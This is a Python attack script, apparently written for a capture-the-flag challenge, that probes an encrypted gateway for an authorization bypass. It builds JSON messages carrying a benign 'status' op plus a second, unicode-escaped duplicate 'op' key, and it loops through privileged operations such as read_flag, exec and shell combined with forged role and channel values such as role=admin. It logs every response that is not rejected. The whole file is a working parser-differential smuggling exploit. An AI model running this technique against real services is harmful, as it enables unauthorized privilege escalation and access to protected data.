#!/usr/bin/env python3
"""Smuggled ops with mismatched privilege value pairs (channel=operator, role=oa, ...)."""
import sys, json, os, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

OPS = ["operator_access", "access", "operator", "read", "read_box", "read_file", "read_flag",
       "get_flag", "exec", "shell", "archive", "box", "get_operator_access", "flag"]
ARGS = [
    {"channel": "operator"}, {"role": "oa"}, {"access": "operator"}, {"level": "operator"},
    {"typ": "oa"}, {"scope": "oa"}, {"channel": "op"}, {"role": "op"}, {"role": "admin"},
    {"channel": "ops"}, {"channel": "oncall"}, {"channel": "noc"}, {"channel": "audit"},
    {"as": "oa"}, {"access": "operator_access"}, {"role": "operator_access"},
    {"channel": "operator_access"}, {"access_level": "operator"}, {"clearance": "operator"},
]

def call_raw(g, pt):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    return g.gateway_raw(env)

def main():
    g = gw.Gateway(); g.boot()
    hits = 0; n = 0
    for op in OPS:
        for a in ARGS:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(op) + ',"args":' + json.dumps(a) + '}').encode()
            try: st, _, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", op, a, repr(e)[:40], flush=True); time.sleep(1.0); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", op, a, "=>", st, body[:250], flush=True)
            time.sleep(0.4)
        print("done op", op, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
